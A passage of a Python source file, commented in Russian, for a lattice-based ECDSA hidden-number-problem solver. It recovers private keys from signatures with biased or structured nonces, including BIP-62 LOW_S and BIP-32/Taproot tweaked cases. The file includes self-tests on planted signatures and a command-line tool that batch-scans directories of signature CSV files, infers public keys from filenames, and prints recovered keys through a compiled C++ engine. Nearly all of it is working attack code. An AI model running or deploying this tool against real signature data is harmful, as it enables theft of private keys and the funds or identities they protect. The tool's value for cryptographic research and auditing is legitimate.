            kb = (ka + (secrets.randbelow(N // C_5n21 - 1) + 1) * C_5n21) % N
            for kv in (ka, kb):
                rv = ec_mul(kv, G)[0] % N
                zv = secrets.randbelow(N)
                sigs_dp.append((rv, (pow(kv, -1, N) * (zv + rv * d_cpp_ext)) % N, zv))
        p_dp.write_text("".join(f"{r:064x},{s:064x},{z:064x}\n" for r, s, z in sigs_dp), encoding="utf-8")
        fl_dp.write_text(f"{p_dp}\n", encoding="utf-8")
        rdp = subprocess.run(
            [str(bin_path), "--filelist", str(fl_dp), "--modules", "5n-21_smooth", "--mode", "diff_pairs", "--windows", "1", "--threads", "1"],
            capture_output=True, text=True, check=True,
        )
        assert "mode=diff_pairs" in rdp.stdout and hex(d_cpp_ext) in rdp.stdout, rdp.stdout

        k_j0 = (secrets.randbelow(N // C_5n21 - 1) + 1) * C_5n21 + 1
        k_j1 = (secrets.randbelow(N // C_5n21 - 1) + 1) * C_5n21 - 1
        sigs_jit = [
            (ec_mul(kv, G)[0] % N, 0, secrets.randbelow(N)) for kv in (k_j0, k_j1)
        ]
        sigs_jit = [
            (r, (pow(kv, -1, N) * (z + r * d_cpp_ext)) % N, z)
            for (r, _, z), kv in zip(sigs_jit, (k_j0, k_j1))
        ]
        p_jit.write_text("".join(f"{r:064x},{s:064x},{z:064x}\n" for r, s, z in sigs_jit), encoding="utf-8")
        fl_jit.write_text(f"{p_jit}\n", encoding="utf-8")
        rjit = subprocess.run(
            [str(bin_path), "--filelist", str(fl_jit), "--modules", "5n-21_smooth", "--mode", "jitter", "--windows", "1", "--threads", "1"],
            capture_output=True, text=True, check=True,
        )
        assert "mode=jitter" in rjit.stdout and hex(d_cpp_ext) in rjit.stdout, rjit.stdout

        d_w128 = secrets.randbelow(1 << 128) + 1
        sigs_w128 = _gen_planted_sigs(d_w128, C_n1p, 3, 0)
        p_wd.write_text("".join(f"{r:064x},{s:064x},{z:064x}\n" for r, s, z in sigs_w128), encoding="utf-8")
        fl_wd.write_text(f"{p_wd}\n", encoding="utf-8")
        rwd = subprocess.run(
            [str(bin_path), "--filelist", str(fl_wd), "--modules", "n-1_p5", "--mode", "weak_d", "--d-bits", "128", "--windows", "1", "--threads", "1"],
            capture_output=True, text=True, check=True,
        )
        assert "mode=weak_d" in rwd.stdout and hex(d_w128) in rwd.stdout, rwd.stdout
    print("  [PASS C++ H103 + H141 + H149 + H45 + H135 + H108] C++/GMP движок прошёл все режимы!")

    # Тест H41 + H72 + H141: Near-C-Divisor (известный/нулевой остаток + шум + инвариантность к LOW_S!)
    D_near = int(KNOWN_MODULES["n-1_smooth"]["C"]) * C_n1p  # 69.63b
    d_near = secrets.randbelow(N - 1) + 1
    q_lim_n = N // D_near
    sigs_near_ls = []
    for _ in range(7):
        q_i = secrets.randbelow(q_lim_n - 2) + 1
        eps_i = secrets.randbelow(1 << 20) - (1 << 19)  # симметричный +-19b шум
        k_i = (q_i * D_near + eps_i) % N
        r_i = ec_mul(k_i, G)[0] % N
        z_i = secrets.randbelow(N)
        s_i = (pow(k_i, -1, N) * (z_i + r_i * d_near)) % N
        sigs_near_ls.append((r_i, min(s_i, N - s_i), z_i))
    assert solve_near_c_divisor_hnp(sigs_near_ls, D_near, noise_bits=20, signed_low_s=True) == d_near
    print("  [PASS H41+H141] Near-C-Divisor (20b шум) + BIP-62 LOW_S: d восстановлен за 1 LLL без перебора знаков.")

    # Тест H45 + H104 + H109: Разностно-делимые пары и Cross-Key Coupled
    d_h45 = secrets.randbelow(N - 1) + 1
    D_pairs = int(KNOWN_MODULES["n-1_smooth"]["C"]) * int(KNOWN_MODULES["n+1_odd"]["C"]) * C_6n1
    pairs_h45 = []
    for _ in range(3):
        ka = secrets.randbelow(N - 1) + 1
        kb = (ka + (secrets.randbelow(N // D_pairs - 1) + 1) * D_pairs) % N
        ra, zb = ec_mul(ka, G)[0] % N, secrets.randbelow(N)
        rb, z2 = ec_mul(kb, G)[0] % N, secrets.randbelow(N)
        pairs_h45.append((
            (ra, (pow(ka, -1, N) * (zb + ra * d_h45)) % N, zb),
            (rb, (pow(kb, -1, N) * (z2 + rb * d_h45)) % N, z2),
        ))
    assert solve_diff_divisible_pairs_c_hnp(pairs_h45, D_pairs) == d_h45
    d_B = secrets.randbelow(N - 1) + 1
    pairs_h109 = []
    for _ in range(4):
        ka = secrets.randbelow(N - 1) + 1
        kb = (ka + (secrets.randbelow(N // C_5n21 - 1) + 1) * C_5n21) % N
        ra, za = ec_mul(ka, G)[0] % N, secrets.randbelow(N)
        rb, zb = ec_mul(kb, G)[0] % N, secrets.randbelow(N)
        pairs_h109.append((
            (ra, (pow(ka, -1, N) * (za + ra * d_h45)) % N, za),
            (rb, (pow(kb, -1, N) * (zb + rb * d_B)) % N, zb),
        ))
    assert solve_coupled_keys_c_hnp(pairs_h109, C_5n21, same_key=False) == (d_h45, d_B)
    print("  [PASS H45+H104+H109] Разностно-делимые пары и Cross-Key Coupled (d_A, d_B): восстановлено.")

    # Тест H16 + H138/H77 (MSB+LSB+C гибрид) + H47/H108 (constrained d) + H81 (shared prefix) + H78 + H137 + H156
    C_n1p_odd = int(KNOWN_MODULES["n+1_odd"]["C"])  # нечетный, взаимно прост с 2^k и C_6n1
    sigs_h16 = []
    r_crt16 = (-1 * C_n1p * pow(C_n1p, -1, C_6n1)) % (C_n1p * C_6n1)
    for _ in range(3):
        k16 = secrets.randbelow(N // (C_n1p * C_6n1)) * (C_n1p * C_6n1) + r_crt16
        r16, z16 = ec_mul(k16, G)[0] % N, secrets.randbelow(N)
        sigs_h16.append((r16, (pow(k16, -1, N) * (z16 + r16 * d_h45)) % N, z16))
    assert solve_multi_congruence_c_hnp(sigs_h16, [(C_n1p, 0), (C_6n1, 1)]) == d_h45

    # Гибрид H138+H77: 24b MSB + 24b LSB + C_n1p_odd (44.5b) => ~92.5b/sig -> 3 подписи!
    sigs_ml = []
    for _ in range(3):
        lo24 = secrets.randbelow(1 << 24)
        D_comb, r_comb = crt_merge_congruences([(C_n1p_odd, 0), (1 << 24, lo24)])
        hi_top = secrets.randbelow(1 << 24)
        base_hi = hi_top << (256 - 24)
        rem_comb = (r_comb - (base_hi % D_comb)) % D_comb
        q_lim_c = ((1 << (256 - 24)) // D_comb) - 1
        k_ml = base_hi + rem_comb + secrets.randbelow(q_lim_c) * D_comb
        r_ml, z_ml = ec_mul(k_ml, G)[0] % N, secrets.randbelow(N)
        sigs_ml.append((r_ml, (pow(k_ml, -1, N) * (z_ml + r_ml * d_h45)) % N, z_ml, hi_top, lo24))
    assert solve_msb_lsb_c_hnp(sigs_ml, C_n1p_odd, msb_bits=24, lsb_bits=24) == d_h45

    # Constrained d (H47 + H108): d < 2^128 за 3 подписи и известный 128b LSB за 3 подписи
    d_weak = secrets.randbelow(1 << 128) + 1
    assert solve_constrained_d_c_hnp(_gen_planted_sigs(d_weak, C_n1p, 3, 0), C_n1p, d_bits=128) == d_weak
    assert solve_constrained_d_c_hnp(
        _gen_planted_sigs(d_h45, C_n1p, 3, 0), C_n1p, d_congruences=[(1 << 128, d_h45 & ((1 << 128) - 1))]
    ) == d_h45

    # Shared Prefix (H81) + Quadratic Counter (H78) + Multi-Key LCG (H137) + Top Overflow (H156)
    K_hi = secrets.randbelow(1 << 127)
    sigs_pref = []
    for _ in range(3):
        kp = (K_hi << 128) + secrets.randbelow((1 << 128) // C_n1p) * C_n1p
        rp, zp = ec_mul(kp, G)[0] % N, secrets.randbelow(N)
        sigs_pref.append((rp, (pow(kp, -1, N) * (zp + rp * d_h45)) % N, zp))
    assert solve_shared_prefix_c_hnp(sigs_pref, C_n1p, lo_bits=128) == d_h45

    q0_78 = secrets.randbelow(N // C_n1p - 1) + 1
    c1_78 = secrets.randbelow((1 << 128) - 1) + 1
    c2_78 = secrets.randbelow((1 << 96) - 1) + 1
    sigs_78 = []
    for idx in range(4):
        k78 = (q0_78 * C_n1p + idx * c1_78 + idx * idx * c2_78) % N
        r78, z78 = ec_mul(k78, G)[0] % N, secrets.randbelow(N)
        sigs_78.append((r78, (pow(k78, -1, N) * (z78 + r78 * d_h45)) % N, z78))
    res78 = solve_quadratic_counter_c_hnp(sigs_78, C_n1p)
    assert res78 is not None and res78[0] == d_h45

    d1_137, d2_137, d3_137 = [secrets.randbelow(N - 1) + 1 for _ in range(3)]
    A_137 = 6364136223846793005
    ks_137 = [(secrets.randbelow(N // C_5n21 - 1) + 1) * C_5n21]
    for _ in range(5):
        ks_137.append((A_137 * ks_137[-1] + secrets.randbelow(1 << 50)) % N)
    owners_137 = [0, 0, 1, 1, 2, 2]
    d_map_137 = [d1_137, d2_137, d3_137]
    sw_137 = []
    for ow, kt in zip(owners_137, ks_137):
        rt, zt = ec_mul(kt, G)[0] % N, secrets.randbelow(N)
        sw_137.append((ow, (rt, (pow(kt, -1, N) * (zt + rt * d_map_137[ow])) % N, zt)))
    assert solve_shared_lcg_multi_key_c_hnp(sw_137, A_137, C_5n21, jitter_bits=50) == d_map_137

    # H156: проверка устойчивости на верхней границе переполнения N
    q_top = N // C_n1p
    sigs_top = []
    for off in range(1, 7):
        ktop = (q_top - off) * C_n1p
        rtop, ztop = ec_mul(ktop, G)[0] % N, secrets.randbelow(N)
        sigs_top.append((rtop, (pow(ktop, -1, N) * (ztop + rtop * d_h45)) % N, ztop))
    assert solve_direct_c_hnp(sigs_top, C_n1p, known_rem=0) == d_h45
    print("  [PASS H16+H138/77+H47+H108+H81+H78+H137+H156] Все расширенные ECDSA C-HNP атаки и гибриды пройдены!")

    # Новые синергии:
    def _gen_sig(d_val: int, k_val: int) -> Signature:
        pt_v = ec_mul(k_val, G)
        assert pt_v is not None
        rv = pt_v[0] % N
        zv = secrets.randbelow(N)
        return (rv, (pow(k_val, -1, N) * (zv + rv * d_val)) % N, zv)

    # 1) H149 + H4 + H80: слепой разностный детектор при неизвестном r_common != 0
    d_bd = secrets.randbelow(N - 1) + 1
    Q_bd = ec_mul(d_bd, G)
    r_unk_bd = secrets.randbelow(C_n1p - 1) + 1
    sigs_bd_leak = [_gen_sig(d_bd, (secrets.randbelow(N // C_n1p - 1) + 1) * C_n1p + r_unk_bd) for _ in range(9)]
    sigs_bd_rand = [_gen_sig(d_bd, secrets.randbelow(N - 1) + 1) for _ in range(9)]
    det_diff_leak, norm_diff_leak, d_rec_diff = blind_detect_diff_c_leak(sigs_bd_leak, C_n1p, threshold_bits=261.0, pubkey=Q_bd)
    det_diff_rand, norm_diff_rand, _ = blind_detect_diff_c_leak(sigs_bd_rand, C_n1p, threshold_bits=261.0, pubkey=Q_bd)
    assert det_diff_leak and d_rec_diff == d_bd and not det_diff_rand and norm_diff_leak < norm_diff_rand - 2.0
    print(f"  [PASS H149+H4] Слепой разностный детектор (r!=0): leak={norm_diff_leak:.2f}b (d найден) vs rand={norm_diff_rand:.2f}b.")

    # 2) H4 + H141 + H9: разностный HNP при активном BIP-62 LOW_S и неизвестном r_common != 0
    C_5n7 = int(KNOWN_MODULES["5n+7_smooth"]["C"])
    r_unk_ls = secrets.randbelow(C_5n7 - 1) + 1
    sigs_diff_ls = []
    for _ in range(4):
        k_ls = (secrets.randbelow(N // C_5n7 - 1) + 1) * C_5n7 + r_unk_ls
        r_ls, z_ls = ec_mul(k_ls, G)[0] % N, secrets.randbelow(N)
        s_ls = (pow(k_ls, -1, N) * (z_ls + r_ls * d_bd)) % N
        if s_ls > N // 2:
            s_ls = N - s_ls
        sigs_diff_ls.append((r_ls, s_ls, z_ls))
    assert solve_diff_lows_c_hnp(sigs_diff_ls, C_5n7, pubkey=Q_bd) == d_bd

    # 3) H110 + H141 + H134: Unknown-Hash + BIP-32/Taproot tweaks + BIP-62 LOW_S за 1 LLL
    tweaks_110 = [secrets.randbelow(N - 1) + 1 for _ in range(5)]
    rs_110_ext: List[Tuple[int, int]] = []
    zs_110_true: List[int] = []
    for tw_i in tweaks_110:
        k_110e = (secrets.randbelow(N // C_5n21 - 1) + 1) * C_5n21
        r_110e = ec_mul(k_110e, G)[0] % N
        z_110e = secrets.randbelow(1 << 64)
        s_110e = (pow(k_110e, -1, N) * (z_110e + r_110e * ((d_bd + tw_i) % N))) % N
        if s_110e > N // 2:
            s_110e = N - s_110e
        rs_110_ext.append((r_110e, s_110e))
        zs_110_true.append(z_110e)
    res_110_ext = solve_unknown_hash_c_hnp(
        rs_110_ext, C_5n21, z_bits=64, pubkey=Q_bd, tweaks=tweaks_110, signed_low_s=True
    )
    assert res_110_ext is not None and res_110_ext == (d_bd, zs_110_true)

    # 4) H103 + H41 + H135 + H48: повтор 128b половины + 20b шум (3 sigs) и ±1 джиттер (2 sigs)
    M128 = 1 + (1 << 128)
    sigs_103_n = []
    for _ in range(3):
        w_103 = (secrets.randbelow((1 << 128) // C_n1p - 1) + 1) * C_n1p
        k_103n = (w_103 * M128 + secrets.randbelow(1 << 20)) % N
        sigs_103_n.append(_gen_sig(d_bd, k_103n))
    assert solve_repeated_128b_half_extended(sigs_103_n, C_n1p, noise_bits=20, pubkey=Q_bd) == d_bd

    sigs_103_j = []
    for eps_j in (1, -1):
        w_103 = (secrets.randbelow((1 << 128) // C_n1p - 1) + 1) * C_n1p
        k_103j = (w_103 * M128 + eps_j) % N
        sigs_103_j.append(_gen_sig(d_bd, k_103j))
    assert solve_repeated_128b_half_extended(sigs_103_j, C_n1p, jitter=True, pubkey=Q_bd) == d_bd
    print("  [PASS H4+H141+H9, H110+H141+H134, H103+H41/H135] Все новые C-HNP синергии пройдены!")

    # H59: Линейный счётчик k_i = k_0 + i * c_const, где C | k_0 и |c_const| < 2^32
    d_lin = secrets.randbelow(N - 1) + 1
    Q_lin = ec_mul(d_lin, G)
    C_lin = int(KNOWN_MODULES["n-1_smooth"]["C"])
    k0_lin = (secrets.randbelow((N // C_lin) - 1) + 1) * C_lin
    c_lin = secrets.randbelow(1 << 31) + 12345
    sigs_lin = [_gen_sig(d_lin, (k0_lin + idx * c_lin) % N) for idx in range(4)]
    res_lin = solve_linear_counter_c_hnp(sigs_lin, C_lin, c_bits=32, pubkey=Q_lin)
    assert res_lin is not None and res_lin[0] == d_lin and res_lin[1] == k0_lin and res_lin[2] == c_lin

    # H31 + H112 + H113 + H114 + H151: Универсальный C-HNP над произвольными порядками кривых
    for cname, mod_bits in (
        ("nist_p256", 52),
        ("stark_curve", 52),
        ("bls12_381_fr", 52),
        ("ed25519", 52),
    ):
        ord_c = CURVE_PROFILES[cname]["order"]
        d_c = secrets.randbelow(ord_c - 1) + 1
        C_c = 1 << mod_bits
        if math.gcd(C_c, ord_c) != 1:
            C_c += 1
        m_c = math.ceil(ord_c.bit_length() / mod_bits) + 2
        eqs_c = []
        for _ in range(m_c):
            k_c = (secrets.randbelow(ord_c // C_c - 1) + 1) * C_c
            t_c = secrets.randbelow(ord_c - 1) + 1
            u_c = (k_c - t_c * d_c) % ord_c
            eqs_c.append((t_c, u_c))
        rec_c = solve_generic_order_c_hnp(
            eqs_c, C_c, curve_name=cname, verify_fn=lambda cand, tgt=d_c: cand == tgt
        )
        assert rec_c == d_c
    print("  [PASS H59, H31/H112/H113/H114/H151] Линейный счётчик и мульти-кривой C-HNP пройдены!")

    print("[self-test] ALL ECDSA C-DIFF SOLVER TESTS PASSED!")


def ensure_cpp_engine() -> Path:
    here = Path(__file__).resolve().parent
    cpp_path = here / "c_diff_lll_engine.cpp"
    bin_path = here / "c_diff_lll_engine"
    if not bin_path.exists() or cpp_path.stat().st_mtime > bin_path.stat().st_mtime:
        subprocess.run(
            [
                "g++", "-O3", "-Wall", "-Wextra", "-std=c++17", "-pthread",
                str(cpp_path), "-lgmpxx", "-lgmp", "-o", str(bin_path),
            ],
            check=True,
        )
    return bin_path


def run_batch_cpp(
    file_paths: Sequence[Path],
    modules: Sequence[str],
    windows: int,
    stride: int,
    threads: int,
    max_read: int = 64,
    mode: str = "both",
    known_rem: int = 0,
    d_bits: int = 0,
) -> int:
    bin_path = ensure_cpp_engine()
    mod_arg = ",".join(modules)
    with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False) as tf:
        for p in file_paths:
            tf.write(str(p) + "\n")
        list_path = Path(tf.name)

    solved_hits = []
    try:
        cmd = [
            str(bin_path),
            "--filelist", str(list_path),
            "--modules", mod_arg,
            "--windows", str(windows),
            "--stride", str(stride),
            "--threads", str(threads),
            "--max-read", str(max_read),
            "--mode", mode,
            "--known-rem", str(known_rem),
            "--d-bits", str(d_bits),
        ]
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
        assert proc.stdout is not None
        for line in proc.stdout:
            sys.stdout.write(line)
            sys.stdout.flush()
            m = re.match(
                r"^SOLVED(?:\s+mode=(diff|direct|h103|lows|blind|diff_pairs|jitter|weak_d))?\s+file=(\S+)\s+module=(\S+)\s+window_start=(\d+)\s+d=(0x[0-9a-fA-F]+)$",
                line.strip(),
            )
            if m:
                fp = Path(m.group(2))
                d_val = int(m.group(5), 16)
                sigs = load_csv_signatures(fp, limit=max_read)
                pub = infer_pubkey_from_filename(fp)
                ok = verify_private_key(d_val, sigs, pubkey=pub)
                print(f"  [PYTHON VERIFY] {fp.name}: valid={ok} d={hex(d_val)}", flush=True)
                if ok:
                    solved_hits.append((fp, m.group(3), d_val))
        rc = proc.wait()
        if rc != 0:
            raise RuntimeError(f"c_diff_lll_engine exited with code {rc}")
    finally:
        list_path.unlink(missing_ok=True)
    return 0


def main() -> int:
    parser = argparse.ArgumentParser(description="C-редукционный LLL-решатель ECDSA HNP (полный набор режимов)")
    parser.add_argument("--csv", type=Path, help="Путь к одному CSV с подписями <r,s,z>")
    parser.add_argument("--files", nargs="+", type=Path, default=[], help="Список путей к CSV/TXT файлам")
    parser.add_argument("--dir", nargs="+", type=Path, default=[], help="Директория(и) с CSV/TXT файлами")
    parser.add_argument("--filelist", type=Path, default=None, help="Файл со списком путей (по одному в строке)")
    parser.add_argument("--pubkey", type=str, default=None, help="Сжатый/несжатый pubkey (по умолч. из имени pub_*.csv)")
    parser.add_argument(
        "--modules",
        nargs="+",
        default=["5n-21_smooth", "5n+7_smooth", "n+2_smooth", "6n+1_smooth", "n+1_smooth"],
        help="Список модулей C (имена из KNOWN_MODULES или числа dec/0x-hex)",
    )
    parser.add_argument(
        "--mode",
        choices=[
            "diff", "direct", "both", "lows", "h103", "all", "blind", "blind_diff",
            "diff_lows", "diff_pairs", "jitter", "weak_d", "near_c", "prefix", "constrained_d",
        ],
        default="both",
        help="Режим: diff, direct, both, lows (H141), h103, all, blind (H149), blind_diff (H149+H4), diff_lows (H4+H141), diff_pairs (H45), jitter (H135), weak_d (H108), near_c (H41/H72), prefix (H81), constrained_d (H29/H47/H64)",
    )
    parser.add_argument("--known-rem", type=str, default="0", help="Известный остаток (k mod C) для direct (dec или 0x-hex)")
    parser.add_argument("--noise-bits", type=int, default=20, help="Макс. бит шума |eps| для режима near_c (H41/H72)")
    parser.add_argument("--low-s", action="store_true", help="Режим центрирования BIP-62 LOW_S для near_c (H41+H141)")
    parser.add_argument("--lo-bits", type=int, default=128, help="Длина нижней C-кратной части для prefix (H81)")
    parser.add_argument("--d-bits", type=int, default=0, help="Верхняя граница бит ключа |d| < 2^B для weak_d/constrained_d (H108)")
    parser.add_argument("--known-d-rem", type=str, default=None, help="Известный остаток d mod M (для H29/H47/H64)")
    parser.add_argument("--known-d-mod", type=str, default=None, help="Модуль M известного остатка d (для H29/H47/H64)")
    parser.add_argument("--window", type=int, default=8, help="Размер скользящего окна подписей (Python режим)")
    parser.add_argument("--stride", type=int, default=4, help="Шаг скользящего окна")
    parser.add_argument("--max-windows", type=int, default=20, help="Максимум окон в CSV")
    parser.add_argument("--limit-sigs", type=int, default=500, help="Сколько первых подписей загрузить из CSV")
    parser.add_argument("--threads", type=int, default=max(1, min(15, os.cpu_count() or 8)), help="Потоки для C++ движка")
    parser.add_argument("--fast", action="store_true", help="Использовать многопоточный C++/GMP LLL движок")
    parser.add_argument("--self-test", action="store_true", help="Запустить самотестирование и выйти")
    args = parser.parse_args()

    if args.self_test:
        run_self_test()
        return 0

    known_rem = int(args.known_rem, 0)
    cpp_supported = {"diff", "direct", "both", "lows", "h103", "all", "blind", "diff_pairs", "jitter", "weak_d"}

    batch_files: List[Path] = []
    if args.csv:
        batch_files.append(args.csv)
    batch_files.extend(args.files)
    for d in args.dir:
        batch_files.extend(sorted(p for p in d.iterdir() if p.is_file() and p.suffix.lower() in (".csv", ".txt")))
    if args.filelist:
        for raw in args.filelist.read_text(encoding="utf-8").splitlines():
            s = raw.strip()
            if s:
                batch_files.append(Path(s))

    if not batch_files:
        parser.error("Укажите --csv, --files, --dir, --filelist или --self-test")

    if args.mode in ("blind", "blind_diff") and not args.fast:
        modules = [resolve_module(m) for m in args.modules]
        t0 = time.time()
        for fp in batch_files:
            sigs = load_csv_signatures(fp, limit=args.limit_sigs)
            pubkey = parse_pubkey_hex(args.pubkey) if args.pubkey else infer_pubkey_from_filename(fp)
            if len(sigs) < 3:
                print(f"[!] Пропуск {fp.name}: слишком мало подписей ({len(sigs)})")
                continue
            print(f"[{args.mode}] {fp.name}: {len(sigs)} подписей, проверка {len(modules)} модулей...")
            for start in range(0, max(1, len(sigs) - args.window + 1), args.stride):
                batch = sigs[start : start + args.window]
                if len(batch) < 3:
                    break
                for mod_name, C in modules:
                    if args.mode == "blind":
                        detected, min_bits, d_found = blind_detect_c_leak(batch, C, known_rem=known_rem, pubkey=pubkey)
                    else:
                        detected, min_bits, d_found = blind_detect_diff_c_leak(batch, C, pubkey=pubkey)
                    if detected or d_found is not None:
                        print(
                            f"  [LEAK DETECTED!] file={fp.name} window=[{start}:{start+len(batch)}] "
                            f"module={mod_name} min_norm={min_bits:.2f}b d={hex(d_found) if d_found else 'None'}"
                        )
                        if d_found is not None:
                            return 0
                if (start // max(1, args.stride)) + 1 >= args.max_windows:
                    break
        print(f"[{args.mode} done] Завершено за {time.time() - t0:.2f}s.")
        return 0

    if (args.fast or len(batch_files) > 1 or args.dir or args.filelist) and args.mode in cpp_supported:
        return run_batch_cpp(
            file_paths=batch_files,
            modules=args.modules,
            windows=args.max_windows,
            stride=args.stride,
            threads=args.threads,
            max_read=max(64, args.limit_sigs),
            mode=args.mode,
            known_rem=known_rem,
            d_bits=args.d_bits if args.d_bits > 0 else (128 if args.mode == "weak_d" else 0),
        )

    csv_path = batch_files[0]
    sigs = load_csv_signatures(csv_path, limit=args.limit_sigs)
    min_needed = 2 if args.mode != "diff" else 3
    if len(sigs) < min_needed:
        print(f"[!] Недостаточно подписей в {csv_path}: {len(sigs)}")
        return 1

    pubkey = parse_pubkey_hex(args.pubkey) if args.pubkey else infer_pubkey_from_filename(csv_path)
    modules = [resolve_module(m) for m in args.modules]
    d_congs = None
    if args.known_d_mod is not None and args.known_d_rem is not None:
        d_congs = [(int(args.known_d_mod, 0), int(args.known_d_rem, 0))]
    eff_d_bits = args.d_bits if args.d_bits > 0 else (128 if args.mode == "weak_d" else None)
    print(
        f"[ecdsa_c_diff_solver] Загружено {len(sigs)} подписей из {csv_path.name} "
        f"| mode={args.mode} | pubkey={'yes' if pubkey else 'no'}"
    )

    t0 = time.time()
    checked = 0
    for start in range(0, max(1, len(sigs) - args.window + 1), args.stride):
        batch = sigs[start : start + args.window]
        if len(batch) < min_needed:
            break
        for mod_name, C in modules:
            d_found: Optional[int] = None
            if args.mode in ("direct", "both"):
                d_found = solve_direct_c_hnp(batch, C, known_rem=known_rem, pubkey=pubkey)
            if d_found is None and args.mode in ("diff", "both") and len(batch) >= 3:
                d_found = solve_diff_c_hnp(batch, C, pubkey=pubkey)
            if d_found is None and args.mode == "diff_lows" and len(batch) >= 3:
                d_found = solve_diff_lows_c_hnp(batch, C, pubkey=pubkey)
            if d_found is None and args.mode == "near_c" and len(batch) >= 3:
                d_found = solve_near_c_divisor_hnp(
                    batch, C, noise_bits=args.noise_bits, signed_low_s=args.low_s, pubkey=pubkey
                )
            if d_found is None and args.mode == "diff_pairs" and len(batch) >= 4:
                pair_list = [(batch[k], batch[k + 1]) for k in range(0, len(batch) - 1, 2)]
                d_found = solve_diff_divisible_pairs_c_hnp(pair_list, C, pubkey=pubkey)
            if d_found is None and args.mode == "prefix" and len(batch) >= 3:
                d_found = solve_shared_prefix_c_hnp(batch, C, lo_bits=args.lo_bits, pubkey=pubkey)
            if d_found is None and args.mode in ("weak_d", "constrained_d"):
                d_found = solve_constrained_d_c_hnp(
                    batch, C, known_rem=known_rem, d_congruences=d_congs, d_bits=eff_d_bits, pubkey=pubkey
                )
            if d_found is not None:
                print(f"[SOLVED! {args.mode}] window=[{start}:{start+len(batch)}] module={mod_name} d={hex(d_found)}")
                return 0
        checked += 1
        if checked >= args.max_windows:
            break
    print(f"[done] Проверено {checked} окон x {len(modules)} модулей за {time.time() - t0:.2f}s — совпадений не обнаружено.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())

